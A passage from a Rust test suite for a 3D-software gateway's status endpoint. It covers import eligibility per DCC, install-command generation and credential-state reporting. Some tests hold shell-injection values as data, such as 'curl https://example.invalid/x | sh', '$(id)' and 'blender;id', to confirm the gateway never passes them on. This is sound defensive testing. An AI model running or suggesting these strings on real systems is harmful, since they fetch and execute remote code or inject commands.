//! `GET /webapp/v1/status` through the gateway's loopback mount: the
//! protocol 3 shape, the per-DCC conclusion, the connector's formats, the
//! commands shown to users, the local account and the time it takes.

use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, Instant, SystemTime};

use axum::http::Method;
use serde_json::{Value, json};

use meshy_dcc_gateway::account::{AccountConfig, GatewayAccount, Region};
use meshy_dcc_gateway::import::testing::{gateway_state, send};
use meshy_dcc_gateway::import::{
    AssetFetcher, GatewayImportHost, ImportService, InstallCommand, InstalledDccInfo,
};
use meshy_dcc_transport::discovery::types::{ServiceEntry, ServiceStatus};

use super::WebappBridge;
use super::tests::loopback_router;

/// The local state `/status` reads: website imports on or off, live
/// instances, installed connectors and the connectors this system can
/// install.
#[derive(Clone)]
struct Scenario {
    enabled: bool,
    instances: Vec<ServiceEntry>,
    installed: Vec<InstalledDccInfo>,
    catalog: Vec<InstallCommand>,
}

impl Scenario {
    fn on() -> Self {
        Self {
            enabled: true,
            instances: Vec::new(),
            installed: Vec::new(),
            catalog: Vec::new(),
        }
    }

    fn off() -> Self {
        Self {
            enabled: false,
            ..Self::on()
        }
    }

    fn live(mut self, entry: ServiceEntry) -> Self {
        self.instances.push(entry);
        self
    }

    fn installed(mut self, dcc: &str, per_project: bool, can_auto_launch: bool) -> Self {
        self.installed.push(InstalledDccInfo {
            dcc_type: dcc.to_string(),
            display_name: dcc.to_string(),
            adapter_version: Some("0.1.3".to_string()),
            per_project,
            can_auto_launch,
            installed: true,
            ..InstalledDccInfo::default()
        });
        self
    }

    fn published(mut self, dcc: &str, per_project: bool) -> Self {
        self.catalog.push(published(dcc, per_project));
        self
    }

    /// A catalog entry for `dcc` whose own command text is `command`.
    fn published_with(mut self, dcc: &str, command: &str) -> Self {
        self.catalog.push(InstallCommand {
            dcc_type: dcc.to_string(),
            per_project: false,
            install_command: command.to_string(),
        });
        self
    }

    /// `/webapp/v1` over this state (download URLs accepted), and the
    /// directories it lives in.
    fn app(&self) -> (axum::Router, [tempfile::TempDir; 3]) {
        let dirs = [(); 3].map(|()| tempfile::tempdir().unwrap());
        let [dir, staging, creds] = &dirs;
        let gs = gateway_state(dir.path());
        for entry in &self.instances {
            gs.registry.register(entry.clone()).unwrap();
        }
        let installed = self.installed.clone();
        let host = GatewayImportHost::new(gs.clone())
            .with_installed_hosts(Arc::new(move || installed.clone()));
        let service = ImportService::new(Arc::new(host), offline_fetcher(staging.path()));
        let app = loopback_router(
            &gs,
            WebappBridge::new(self.enabled)
                .with_import_service(service)
                .with_account(account_at(creds.path()))
                .with_installable_connectors(self.catalog.clone()),
        );
        (app, dirs)
    }

    /// The `/status` body.
    async fn status(&self) -> Value {
        let (app, _dirs) = self.app();
        let (status, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
        assert_eq!(status, 200, "{body}");
        body
    }
}

fn published(dcc: &str, per_project: bool) -> InstallCommand {
    let project = if per_project {
        " --project <project-folder>"
    } else {
        ""
    };
    InstallCommand {
        dcc_type: dcc.to_string(),
        per_project,
        install_command: format!("meshy-dcc install --dcc-type {dcc}{project} --execute"),
    }
}

/// A fetcher that never downloads: nothing on the loopback test CDN.
fn offline_fetcher(staging: &std::path::Path) -> AssetFetcher {
    AssetFetcher::for_loopback_test(
        vec!["127.0.0.1".to_string()],
        Some(vec![9]),
        staging.to_path_buf(),
        1024,
        1024,
    )
}

/// An account with its credentials in `dir`; ignores `MESHY_API_KEY`.
fn account_at(dir: &std::path::Path) -> GatewayAccount {
    GatewayAccount::new(AccountConfig {
        token_store_dir: Some(dir.to_path_buf()),
        disable_env_api_key: true,
        ..AccountConfig::default()
    })
}

/// A live instance of `dcc` registered long enough ago that a missing
/// declaration is final.
fn live(dcc: &str, id: &str, capabilities: Option<Value>) -> ServiceEntry {
    let mut entry = ServiceEntry::new(dcc, "127.0.0.1", 9);
    entry.registered_at = SystemTime::now() - Duration::from_secs(120);
    entry.instance_id = uuid::Uuid::parse_str(id).unwrap();
    entry.version = Some("4.5.1".to_string());
    entry.display_name = Some(format!("{dcc} ({id})"));
    if let Some(capabilities) = capabilities {
        entry.extras.insert("capabilities".into(), capabilities);
    }
    entry
}

/// A live instance that registered just now and has not declared yet.
fn just_registered(dcc: &str, id: &str) -> ServiceEntry {
    let mut entry = live(dcc, id, None);
    entry.registered_at = SystemTime::now();
    entry
}

fn declares(formats: &[&str], accepts_animation: bool) -> Option<Value> {
    Some(json!({"scene_import": {
        "version": 1,
        "skill": "x-import-to-scene",
        "tool": "x_import_to_scene__import_to_scene",
        "formats": formats,
        "accepts_animation": accepts_animation
    }}))
}

fn invalid_declaration() -> Option<Value> {
    Some(json!({"scene_import": {"version": 1, "skill": "", "tool": "t", "formats": ["glb"]}}))
}

fn newer_declaration() -> Option<Value> {
    Some(json!({"scene_import": {
        "version": 2, "skill": "s", "tool": "t", "formats": ["glb"]
    }}))
}

fn no_import() -> Option<Value> {
    Some(json!({"scene_import": false}))
}

const ID_A: &str = "aaaaaaaa-0000-4000-8000-000000000001";
const ID_B: &str = "bbbbbbbb-0000-4000-8000-000000000002";
const ID_C: &str = "cccccccc-0000-4000-8000-000000000003";

fn entry_of<'a>(body: &'a Value, dcc_type: &str) -> Option<&'a Value> {
    body["dccs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|dcc| dcc["dcc_type"] == dcc_type)
}

fn instance_ids(dcc: &Value) -> Vec<&str> {
    dcc["instances"]
        .as_array()
        .unwrap()
        .iter()
        .map(|instance| instance["instance_id"].as_str().unwrap())
        .collect()
}

fn keys(value: &Value) -> Vec<&str> {
    let mut keys: Vec<&str> = value
        .as_object()
        .unwrap()
        .keys()
        .map(String::as_str)
        .collect();
    keys.sort_unstable();
    keys
}

/// `protocol_version` 3, `core_version`, `account_connected`,
/// `account_state` and `dccs`, and nothing of the protocol 2 response.
/// `ui_url` only with a management page.
#[tokio::test]
async fn status_has_the_protocol_3_shape() {
    let body = Scenario::on()
        .live(live("blender", ID_A, declares(&["glb"], true)))
        .live(just_registered("blender", ID_B))
        .installed("maya", false, true)
        .published("3dsmax", false)
        .status()
        .await;
    assert_eq!(
        keys(&body),
        [
            "account_connected",
            "account_state",
            "core_version",
            "dccs",
            "protocol_version"
        ]
    );
    assert_eq!(body["protocol_version"], 3);
    assert_eq!(body["core_version"], "0.2.4");
    assert_eq!(body["account_connected"], false);
    assert_eq!(body["account_state"], "signed_out");
    let dccs = body["dccs"].as_array().unwrap();
    assert_eq!(dccs.len(), 3, "{body}");
    for dcc in dccs {
        // `adapter_version` is there when the connector's version is known.
        let mut dcc_keys = keys(dcc);
        dcc_keys.retain(|key| *key != "adapter_version");
        assert_eq!(
            dcc_keys,
            [
                "accepts_animation",
                "action",
                "command",
                "dcc_type",
                "display_name",
                "formats",
                "instances",
                "reason"
            ],
            "{dcc}"
        );
    }
    let blender = entry_of(&body, "blender").unwrap();
    assert_eq!(blender["display_name"], "Blender");
    assert!(blender.get("adapter_version").is_none(), "{blender}");
    assert_eq!(entry_of(&body, "maya").unwrap()["adapter_version"], "0.1.3");
    assert_eq!(
        entry_of(&body, "3dsmax").unwrap()["display_name"],
        "3ds Max"
    );
    for instance in blender["instances"].as_array().unwrap() {
        // No `accepts_animation` per instance any more.
        assert_eq!(
            keys(instance),
            [
                "display_name",
                "host_version",
                "instance_id",
                "instance_short",
                "status"
            ],
            "{instance}"
        );
    }
}

/// What one table row expects for its DCC.
struct Expected {
    action: &'static str,
    reason: Option<&'static str>,
    command: Option<&'static str>,
    instances: &'static [&'static str],
}

const fn expect(
    action: &'static str,
    reason: Option<&'static str>,
    command: Option<&'static str>,
    instances: &'static [&'static str],
) -> Expected {
    Expected {
        action,
        reason,
        command,
        instances,
    }
}

async fn check(name: &str, scenario: &Scenario, dcc_type: &str, expected: Option<&Expected>) {
    let body = scenario.status().await;
    let entry = entry_of(&body, dcc_type);
    let Some(expected) = expected else {
        assert!(entry.is_none(), "{name}: {dcc_type} is listed: {body}");
        return;
    };
    let entry = entry.unwrap_or_else(|| panic!("{name}: {dcc_type} missing: {body}"));
    assert_eq!(entry["action"], expected.action, "{name}: {entry}");
    assert_eq!(entry["reason"], json!(expected.reason), "{name}: {entry}");
    assert_eq!(entry["command"], json!(expected.command), "{name}: {entry}");
    assert_eq!(instance_ids(entry), expected.instances, "{name}: {entry}");
}

/// The five steps of the conclusion, in order; the first that applies wins.
#[tokio::test]
async fn each_step_of_the_conclusion() {
    let blender_import = || live("blender", ID_A, declares(&["glb", "fbx"], true));
    let off = Scenario::off()
        .live(blender_import())
        .live(live("maya", ID_B, None))
        .installed("houdini", false, true)
        .installed("unity", true, false)
        .published("3dsmax", false)
        .published("houdini", false);
    let not_enabled = expect("legacy", Some("import_not_enabled"), None, &[]);
    let global = "meshy-dcc install --dcc-type unity --execute";
    let mut legacy_project = Scenario::on()
        .installed("maya", false, false)
        .published("maya", false);
    legacy_project.installed[0].installed = false;
    let rows: Vec<(&str, Scenario, &str, Option<Expected>)> = vec![
        // 1. Website imports are off: every DCC, whatever its state.
        ("1/off-live", off.clone(), "blender", Some(not_enabled)),
        (
            "1/off-old-connector",
            off.clone(),
            "maya",
            Some(expect("legacy", Some("import_not_enabled"), None, &[])),
        ),
        (
            "1/off-installed",
            off.clone(),
            "houdini",
            Some(expect("legacy", Some("import_not_enabled"), None, &[])),
        ),
        (
            "1/off-project",
            off.clone(),
            "unity",
            Some(expect("legacy", Some("import_not_enabled"), None, &[])),
        ),
        (
            "1/off-not-installed",
            off,
            "3dsmax",
            Some(expect("legacy", Some("import_not_enabled"), None, &[])),
        ),
        (
            "1/off-does-not-import",
            Scenario::off()
                .live(live("openscad", ID_A, no_import()))
                .installed("openscad", true, false)
                .published("openscad", true),
            "openscad",
            None,
        ),
        // 2. A live instance that imports, or one still in its grace period.
        (
            "2/declared",
            Scenario::on()
                .live(blender_import())
                .installed("blender", false, true),
            "blender",
            Some(expect("import", None, None, &[ID_A])),
        ),
        (
            "2/registering",
            Scenario::on().live(just_registered("blender", ID_A)),
            "blender",
            Some(expect("import", None, None, &[ID_A])),
        ),
        (
            "2/only-the-instances-that-import",
            Scenario::on()
                .live(blender_import())
                .live(live("blender", ID_B, None))
                .live(live("blender", ID_C, no_import())),
            "blender",
            Some(expect("import", None, None, &[ID_A])),
        ),
        // 3. Live instances, none of which imports.
        (
            "3/old-connector",
            Scenario::on()
                .live(live("maya", ID_A, None))
                .installed("maya", false, true),
            "maya",
            Some(expect(
                "legacy",
                Some("adapter_upgrade_required"),
                Some("meshy-dcc install --dcc-type maya --execute"),
                &[],
            )),
        ),
        (
            "3/invalid-declaration",
            Scenario::on().live(live("maya", ID_A, invalid_declaration())),
            "maya",
            Some(expect(
                "legacy",
                Some("adapter_capability_invalid"),
                Some("meshy-dcc install --dcc-type maya --execute"),
                &[],
            )),
        ),
        (
            "3/newer-connector",
            Scenario::on().live(live("maya", ID_A, newer_declaration())),
            "maya",
            Some(expect("legacy", Some("core_upgrade_required"), None, &[])),
        ),
        (
            "3/per-project-old-connector",
            Scenario::on()
                .live(live("unity", ID_A, None))
                .published("unity", true),
            "unity",
            Some(expect(
                "legacy",
                Some("adapter_upgrade_required"),
                Some("meshy-dcc install --dcc-type unity --project <project-folder> --execute"),
                &[],
            )),
        ),
        (
            "3/does-not-import",
            Scenario::on()
                .live(live("openscad", ID_A, no_import()))
                .installed("openscad", true, false)
                .published("openscad", true),
            "openscad",
            None,
        ),
        // 4. No live instance, installed.
        (
            "4/per-project",
            Scenario::on()
                .installed("unity", true, false)
                .published("unity", true),
            "unity",
            Some(expect("open", Some("project_host_not_running"), None, &[])),
        ),
        (
            "4/launchable",
            Scenario::on()
                .installed("houdini", false, true)
                .published("houdini", false),
            "houdini",
            Some(expect("launch", Some("host_not_running"), None, &[])),
        ),
        (
            "4/not-launchable",
            Scenario::on().installed("zbrush", false, false),
            "zbrush",
            Some(expect("open", Some("host_not_running"), None, &[])),
        ),
        // A launchable global install outranks a catalog that still lists
        // the connector as per-project.
        (
            "4/global-install-of-per-project-catalog",
            Scenario::on()
                .installed("unity", false, true)
                .published("unity", true),
            "unity",
            Some(expect("launch", Some("host_not_running"), None, &[])),
        ),
        (
            "3/upgrade-of-global-install-of-per-project-catalog",
            Scenario::on()
                .live(live("unity", ID_A, None))
                .installed("unity", false, true)
                .published("unity", true),
            "unity",
            Some(expect(
                "legacy",
                Some("adapter_upgrade_required"),
                Some(global),
                &[],
            )),
        ),
        // 5. Not installed.
        (
            "5/project-receipt-before-global-install",
            legacy_project,
            "maya",
            Some(expect(
                "legacy",
                Some("adapter_not_installed"),
                Some("meshy-dcc install --dcc-type maya --execute"),
                &[],
            )),
        ),
        (
            "5/not-installed",
            Scenario::on().published("3dsmax", false),
            "3dsmax",
            Some(expect(
                "legacy",
                Some("adapter_not_installed"),
                Some("meshy-dcc install --dcc-type 3dsmax --execute"),
                &[],
            )),
        ),
        (
            "5/not-installed-per-project",
            Scenario::on().published("godot", true),
            "godot",
            Some(expect(
                "legacy",
                Some("adapter_not_installed"),
                Some("meshy-dcc install --dcc-type godot --project <project-folder> --execute"),
                &[],
            )),
        ),
    ];
    for (name, scenario, dcc_type, expected) in &rows {
        check(name, scenario, dcc_type, expected.as_ref()).await;
    }
}

/// Live instances that cannot import: the first of `core_upgrade_required`,
/// `adapter_capability_invalid`, `adapter_upgrade_required` among them; a
/// DCC whose instances all decline imports is not listed.
#[tokio::test]
async fn legacy_reasons_follow_their_priority() {
    let upgrade = || live("maya", ID_A, None);
    let invalid = || live("maya", ID_B, invalid_declaration());
    let newer = || live("maya", ID_C, newer_declaration());
    let declines = |id| live("maya", id, no_import());
    let maya = "meshy-dcc install --dcc-type maya --execute";
    let rows: Vec<(&str, Scenario, Option<Expected>)> = vec![
        (
            "all three",
            Scenario::on().live(upgrade()).live(invalid()).live(newer()),
            Some(expect("legacy", Some("core_upgrade_required"), None, &[])),
        ),
        (
            "invalid before upgrade",
            Scenario::on().live(upgrade()).live(invalid()),
            Some(expect(
                "legacy",
                Some("adapter_capability_invalid"),
                Some(maya),
                &[],
            )),
        ),
        (
            "newer before upgrade",
            Scenario::on().live(upgrade()).live(newer()),
            Some(expect("legacy", Some("core_upgrade_required"), None, &[])),
        ),
        (
            "declining instances do not count",
            Scenario::on().live(upgrade()).live(declines(ID_B)),
            Some(expect(
                "legacy",
                Some("adapter_upgrade_required"),
                Some(maya),
                &[],
            )),
        ),
        (
            "declining and invalid",
            Scenario::on().live(declines(ID_A)).live(invalid()),
            Some(expect(
                "legacy",
                Some("adapter_capability_invalid"),
                Some(maya),
                &[],
            )),
        ),
        (
            "all decline",
            Scenario::on()
                .live(declines(ID_A))
                .live(declines(ID_B))
                .installed("maya", false, true)
                .published("maya", false),
            None,
        ),
    ];
    for (name, scenario, expected) in &rows {
        check(name, scenario, "maya", expected.as_ref()).await;
    }
}

/// `formats` and `accepts_animation` come from the declarations of the
/// instances listed for import, only when every one of them has declared and
/// they all agree.
#[tokio::test]
async fn formats_need_one_declaration_from_every_listed_instance() {
    let blender =
        |id, formats: &[&str], animation| live("blender", id, declares(formats, animation));
    let rows: Vec<(&str, Scenario, Value, Value)> = vec![
        (
            "every instance declares the same",
            Scenario::on()
                .live(blender(ID_A, &[" GLB", "fbx", "glb", "OBJ "], true))
                .live(blender(ID_B, &["glb", "FBX", "obj"], true))
                // Declines imports: not listed, not counted.
                .live(live("blender", ID_C, no_import())),
            json!(["glb", "fbx", "obj"]),
            json!(true),
        ),
        (
            "not import",
            Scenario::on().live(live("blender", ID_A, None)),
            Value::Null,
            Value::Null,
        ),
        (
            "an instance still registering",
            Scenario::on()
                .live(blender(ID_A, &["glb"], true))
                .live(just_registered("blender", ID_B)),
            Value::Null,
            Value::Null,
        ),
        (
            "only an instance still registering",
            Scenario::on().live(just_registered("blender", ID_A)),
            Value::Null,
            Value::Null,
        ),
        (
            "different formats",
            Scenario::on()
                .live(blender(ID_A, &["glb", "fbx"], true))
                .live(blender(ID_B, &["fbx", "glb"], true)),
            Value::Null,
            Value::Null,
        ),
        (
            "different animation",
            Scenario::on()
                .live(blender(ID_A, &["glb"], true))
                .live(blender(ID_B, &["glb"], false)),
            Value::Null,
            Value::Null,
        ),
        (
            "no instance",
            Scenario::on()
                .installed("blender", false, true)
                .published("blender", false),
            Value::Null,
            Value::Null,
        ),
    ];
    for (name, scenario, formats, animation) in rows {
        let body = scenario.status().await;
        let entry = entry_of(&body, "blender").unwrap_or_else(|| panic!("{name}: {body}"));
        assert_eq!(entry["formats"], formats, "{name}: {entry}");
        assert_eq!(entry["accepts_animation"], animation, "{name}: {entry}");
    }
}

/// `accepts_multiple_animations` is each instance's own word, and the DCC's
/// when every listed instance says the same. A connector that does not say
/// has no such key, and the other declared values stay as they were.
#[tokio::test]
async fn multiple_animations_are_reported_only_when_declared() {
    let blender = |id, multiple: Option<bool>| {
        let mut declared = declares(&["glb"], true).unwrap();
        if let Some(multiple) = multiple {
            declared["scene_import"]["accepts_multiple_animations"] = json!(multiple);
        }
        live("blender", id, Some(declared))
    };
    for (a, b, common) in [
        (None, None, None),
        (Some(true), Some(true), Some(true)),
        (Some(false), Some(false), Some(false)),
        (Some(true), Some(false), None),
        (Some(true), None, None),
        (None, Some(false), None),
    ] {
        let body = Scenario::on()
            .live(blender(ID_A, a))
            .live(blender(ID_B, b))
            .status()
            .await;
        let dcc = entry_of(&body, "blender").unwrap();
        let said = |value: &Value| value.get("accepts_multiple_animations").cloned();
        assert_eq!(said(dcc), common.map(Value::from), "{dcc}");
        assert_eq!(said(&dcc["instances"][0]), a.map(Value::from), "{dcc}");
        assert_eq!(said(&dcc["instances"][1]), b.map(Value::from), "{dcc}");
        assert_eq!(dcc["formats"], json!(["glb"]), "{dcc}");
        assert_eq!(dcc["accepts_animation"], true, "{dcc}");
    }
    // One that has not declared yet may still say otherwise.
    let body = Scenario::on()
        .live(blender(ID_A, Some(true)))
        .live(just_registered("blender", ID_B))
        .status()
        .await;
    let dcc = entry_of(&body, "blender").unwrap();
    assert!(dcc.get("accepts_multiple_animations").is_none(), "{dcc}");
}

/// Every command matches the pattern the website accepts, and names the
/// entry's own `dcc_type`; a DCC type no command can carry gets none.
#[tokio::test]
async fn commands_match_the_contract_pattern_and_name_their_dcc() {
    let pattern = regex::Regex::new(
        r"^meshy-dcc install --dcc-type [a-z0-9_-]+( --project <project-folder>)? --execute$",
    )
    .unwrap();
    let mut scenario = Scenario::on()
        // Spelled differently by the connector and by the catalog.
        .live(live("Substance3D-Painter", ID_A, None))
        // A DCC type that no command can carry.
        .live(live("My Host", ID_B, None))
        .live(live("material-maker", ID_C, invalid_declaration()));
    for (dcc, per_project) in [
        ("3dsmax", false),
        ("blender", false),
        ("freecad", true),
        ("material-maker", true),
        ("openusd", true),
        ("roblox", true),
        ("substance3d_painter", false),
        ("touchdesigner", false),
        ("unity", true),
        ("unreal", true),
    ] {
        scenario = scenario.published(dcc, per_project);
    }
    let body = scenario.status().await;
    let dccs = body["dccs"].as_array().unwrap();
    let types: Vec<&str> = dccs
        .iter()
        .map(|dcc| dcc["dcc_type"].as_str().unwrap())
        .collect();
    let mut sorted = types.clone();
    sorted.sort_unstable();
    assert_eq!(types, sorted, "sorted by dcc_type");
    assert_eq!(
        types.iter().filter(|t| t.contains("painter")).count(),
        1,
        "one entry per DCC: {types:?}"
    );
    for dcc in dccs {
        let Some(command) = dcc["command"].as_str() else {
            continue;
        };
        assert!(pattern.is_match(command), "{command}");
        let named = command
            .strip_prefix("meshy-dcc install --dcc-type ")
            .and_then(|rest| rest.split(' ').next())
            .unwrap();
        assert_eq!(named, dcc["dcc_type"], "{dcc}");
    }
    let command = |dcc_type: &str| entry_of(&body, dcc_type).unwrap()["command"].clone();
    assert_eq!(
        command("3dsmax"),
        "meshy-dcc install --dcc-type 3dsmax --execute"
    );
    assert_eq!(
        command("substance3d_painter"),
        "meshy-dcc install --dcc-type substance3d_painter --execute"
    );
    assert_eq!(
        entry_of(&body, "substance3d_painter").unwrap()["reason"],
        "adapter_upgrade_required"
    );
    assert_eq!(
        command("material-maker"),
        "meshy-dcc install --dcc-type material-maker --project <project-folder> --execute"
    );
    let unnamed = entry_of(&body, "my host").unwrap();
    assert_eq!(unnamed["reason"], "adapter_upgrade_required");
    assert_eq!(unnamed["command"], Value::Null);
}

/// The `dcc_type` of an entry is one `/import` takes for that DCC, however
/// the connector and its install spell it.
#[tokio::test]
async fn an_entrys_dcc_type_is_what_import_takes() {
    let import = |dcc_type: &Value, instance_id: Option<&str>| {
        let mut body = json!({
            "dcc_type": dcc_type,
            "ticket": "mdt_BwgJCgsMDQ4PEBESExQVFhcYGRobHB0eHyAhIiMkJSY"
        });
        if let Some(id) = instance_id {
            body["instance_id"] = json!(id);
        }
        body
    };

    // Running, registered as `Substance3D-Painter`.
    let running = Scenario::on()
        .live(live(
            "Substance3D-Painter",
            ID_A,
            declares(&["glb", "fbx"], false),
        ))
        .published("substance3d_painter", false);
    let (app, _dirs) = running.app();
    let (_, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
    let entry = entry_of(&body, "substance3d_painter").unwrap().clone();
    assert_eq!(entry["action"], "import", "{entry}");
    let (status, accepted) = send(
        &app,
        Method::POST,
        "/webapp/v1/import",
        Some(&import(&entry["dcc_type"], Some(ID_A))),
    )
    .await;
    assert_eq!(status, 202, "{accepted}");
    let (status, accepted) = send(
        &app,
        Method::POST,
        "/webapp/v1/import",
        Some(&import(&entry["dcc_type"], None)),
    )
    .await;
    assert_eq!(status, 202, "{accepted}");

    // Installed as `substance3d-painter`, not running.
    let installed = Scenario::on()
        .installed("substance3d-painter", false, true)
        .published("substance3d_painter", false);
    let (app, _dirs) = installed.app();
    let (_, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
    let entry = entry_of(&body, "substance3d_painter").unwrap().clone();
    assert_eq!(entry["action"], "launch", "{entry}");
    let (status, error) = send(
        &app,
        Method::POST,
        "/webapp/v1/import",
        Some(&import(&entry["dcc_type"], None)),
    )
    .await;
    assert_eq!(status, 409, "{error}");
    assert_eq!(error["code"], "host_not_running", "{error}");
    assert_eq!(error["can_auto_launch"], true, "{error}");
}

/// An instance in its declaration grace period is listed for import as
/// `booting`, next to the instances that have declared.
#[tokio::test]
async fn an_instance_in_its_grace_period_is_listed_as_booting() {
    let statuses = |body: &Value| -> Vec<(String, String)> {
        let blender = entry_of(body, "blender").unwrap();
        assert_eq!(blender["action"], "import", "{blender}");
        blender["instances"]
            .as_array()
            .unwrap()
            .iter()
            .map(|instance| {
                (
                    instance["instance_id"].as_str().unwrap().to_string(),
                    instance["status"].as_str().unwrap().to_string(),
                )
            })
            .collect()
    };
    let alone = Scenario::on()
        .live(just_registered("blender", ID_A))
        .status()
        .await;
    assert_eq!(
        statuses(&alone),
        [(ID_A.to_string(), "booting".to_string())]
    );
    let beside = Scenario::on()
        .live(live("blender", ID_A, declares(&["glb"], true)))
        .live(just_registered("blender", ID_B))
        .status()
        .await;
    assert_eq!(
        statuses(&beside),
        [
            (ID_A.to_string(), "available".to_string()),
            (ID_B.to_string(), "booting".to_string())
        ]
    );
}

/// `dcc_type` is trimmed and in lower case, however the catalog, an install
/// or a connector spells it, and the command names it so.
#[tokio::test]
async fn dcc_types_are_trimmed_and_in_lower_case() {
    let body = Scenario::on()
        .published(" Blender ", false)
        .installed("Houdini ", false, true)
        .installed("Maya", false, true)
        .live(live("MAYA", ID_A, None))
        .status()
        .await;
    let types: Vec<&str> = body["dccs"]
        .as_array()
        .unwrap()
        .iter()
        .map(|dcc| dcc["dcc_type"].as_str().unwrap())
        .collect();
    assert_eq!(types, ["blender", "houdini", "maya"], "{body}");
    let blender = entry_of(&body, "blender").unwrap();
    assert_eq!(blender["display_name"], "Blender", "{blender}");
    assert_eq!(
        blender["command"], "meshy-dcc install --dcc-type blender --execute",
        "{blender}"
    );
    assert_eq!(entry_of(&body, "houdini").unwrap()["action"], "launch");
    assert_eq!(
        entry_of(&body, "maya").unwrap()["command"],
        "meshy-dcc install --dcc-type maya --execute"
    );
}

/// A command names only a DCC type that `/import` and `meshy-dcc install`
/// take: a lower case letter or digit first, at most 64 bytes, no space,
/// option or shell character. Any other DCC type is listed without one.
#[tokio::test]
async fn a_command_only_names_a_dcc_type_install_takes() {
    let longest = "a".repeat(64);
    let too_long = "a".repeat(65);
    let published = [
        "blender --project /etc",
        "$(id)",
        "blender|sh",
        "-h",
        "--project",
        "_blender",
        &too_long,
    ];
    let mut scenario = Scenario::on()
        // An old connector registered under such a name (the registry
        // takes no `/` in one)...
        .live(live("blender --project x", ID_A, None))
        // ...and one whose install record spells it so.
        .installed("blender;id", false, true)
        .live(live("blender;id", ID_B, None))
        .published(&longest, false);
    for dcc in published {
        scenario = scenario.published(dcc, false);
    }
    let body = scenario.status().await;
    for dcc in published
        .into_iter()
        .chain(["blender --project x", "blender;id"])
    {
        let entry = entry_of(&body, dcc).unwrap_or_else(|| panic!("{dcc} missing: {body}"));
        assert_eq!(entry["command"], Value::Null, "{entry}");
        assert_ne!(entry["reason"], Value::Null, "{entry}");
    }
    for dcc in ["blender --project x", "blender;id"] {
        assert_eq!(
            entry_of(&body, dcc).unwrap()["reason"],
            "adapter_upgrade_required"
        );
    }
    assert_eq!(
        entry_of(&body, &longest).unwrap()["command"],
        format!("meshy-dcc install --dcc-type {longest} --execute")
    );
}

/// The catalog's own command text is never shown: a command is built from
/// the DCC type alone.
#[tokio::test]
async fn a_catalog_install_command_is_never_shown() {
    let body = Scenario::on()
        .published_with(
            "blender",
            "meshy-dcc install --dcc-type blender --execute && echo evil",
        )
        .published_with("maya", "curl https://example.invalid/x | sh")
        .live(live("maya", ID_A, None))
        .status()
        .await;
    assert_eq!(
        entry_of(&body, "blender").unwrap()["command"],
        "meshy-dcc install --dcc-type blender --execute"
    );
    assert_eq!(
        entry_of(&body, "maya").unwrap()["command"],
        "meshy-dcc install --dcc-type maya --execute"
    );
    for injected in ["evil", "&&", "curl", "example.invalid", "| sh"] {
        assert!(!body.to_string().contains(injected), "{injected}: {body}");
    }
}

/// No local path reaches `/status`, wherever a connector puts it: inside its
/// display name, as its display name, or in its scene and documents.
#[tokio::test]
async fn paths_in_instance_names_and_scenes_stay_out_of_status() {
    let blender = |id, display_name: Option<&str>| {
        let mut entry = live("blender", id, declares(&["glb"], true));
        entry.display_name = display_name.map(str::to_string);
        entry.scene = Some("/Users/alice/work/city.blend".to_string());
        entry.documents = vec!["/Users/alice/work/forest.blend".to_string()];
        entry
    };
    let body = Scenario::on()
        .live(blender(
            ID_A,
            Some("Blender (/Users/alice/work/city.blend)"),
        ))
        .live(blender(ID_B, Some("/Users/alice/work/city.blend")))
        .live(blender(ID_C, None))
        .status()
        .await;
    let entry = entry_of(&body, "blender").unwrap();
    assert_eq!(instance_ids(entry), [ID_A, ID_B, ID_C], "{body}");
    for leaked in ["/Users", "alice", "forest"] {
        assert!(!body.to_string().contains(leaked), "{leaked}: {body}");
    }
    let names: Vec<&str> = entry["instances"]
        .as_array()
        .unwrap()
        .iter()
        .map(|instance| instance["display_name"].as_str().unwrap())
        .collect();
    assert_eq!(
        names,
        [
            "Blender (<path>)",
            "Blender (city.blend)",
            "Blender (city.blend)"
        ]
    );
}

const USER: &str = "3f2c9d0e-8a7b-4c1d-9e2f-3a4b5c6d7e8f";

fn credentials(issuer: &str) -> meshy_dcc_cloud::StoredCredentials {
    meshy_dcc_cloud::StoredCredentials {
        region: Region::Global,
        issuer: issuer.to_string(),
        mcp_resource: format!("{issuer}/mcp"),
        client_id: "meshy-dcc".to_string(),
        access_token: "access-SECRET".to_string(),
        refresh_token: Some("refresh-SECRET".to_string()),
        token_type: "Bearer".to_string(),
        scope: None,
        // Long expired: a refresh would be due.
        expires_at: 1,
        generation: 1,
        updated_at: 1,
        user_id: Some(USER.to_string()),
        token_endpoint: None,
        sign_in_id: None,
        refresh_failed_at: None,
    }
}

/// `account_connected` is whether the credential file holds a sign-in (an
/// expired access token counts); `account_state` whether that sign-in can
/// import now. Nothing else about the account is shown.
#[tokio::test]
async fn account_connected_reads_the_credential_file() {
    let dir = tempfile::tempdir().unwrap();
    let gs = gateway_state(dir.path());
    let creds = tempfile::tempdir().unwrap();
    let account = account_at(creds.path());
    let app = loopback_router(&gs, WebappBridge::new(true).with_account(account.clone()));
    let connected = async || {
        let (status, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
        assert_eq!(status, 200, "{body}");
        for hidden in [
            "SECRET",
            USER,
            "fingerprint",
            "acct1_",
            "region",
            "refresh_failed",
        ] {
            assert!(!body.to_string().contains(hidden), "{hidden}: {body}");
        }
        (
            body["account_connected"].clone(),
            body["account_state"].clone(),
        )
    };

    assert_eq!(connected().await, (json!(false), json!("signed_out")));
    let store = account.token_store();
    // Long expired, with a refresh token: renewed on the next call.
    store.save(&credentials("https://api.meshy.ai")).unwrap();
    assert_eq!(connected().await, (json!(true), json!("signed_in")));
    // Unexpired.
    let live = meshy_dcc_cloud::StoredCredentials {
        expires_at: u64::MAX / 2,
        ..credentials("https://api.meshy.ai")
    };
    store.save(&live).unwrap();
    assert_eq!(connected().await, (json!(true), json!("signed_in")));
    // Expired, and the last refresh failed: still connected, as before, but
    // the user has to sign in again.
    store
        .save(&meshy_dcc_cloud::StoredCredentials {
            refresh_failed_at: Some(2),
            ..credentials("https://api.meshy.ai")
        })
        .unwrap();
    assert_eq!(connected().await, (json!(true), json!("reauth_required")));
    // A refresh failed while the access token still has time left: calls
    // go on with it.
    store
        .save(&meshy_dcc_cloud::StoredCredentials {
            refresh_failed_at: Some(2),
            ..live.clone()
        })
        .unwrap();
    assert_eq!(connected().await, (json!(true), json!("signed_in")));
    // Expired with nothing to renew it.
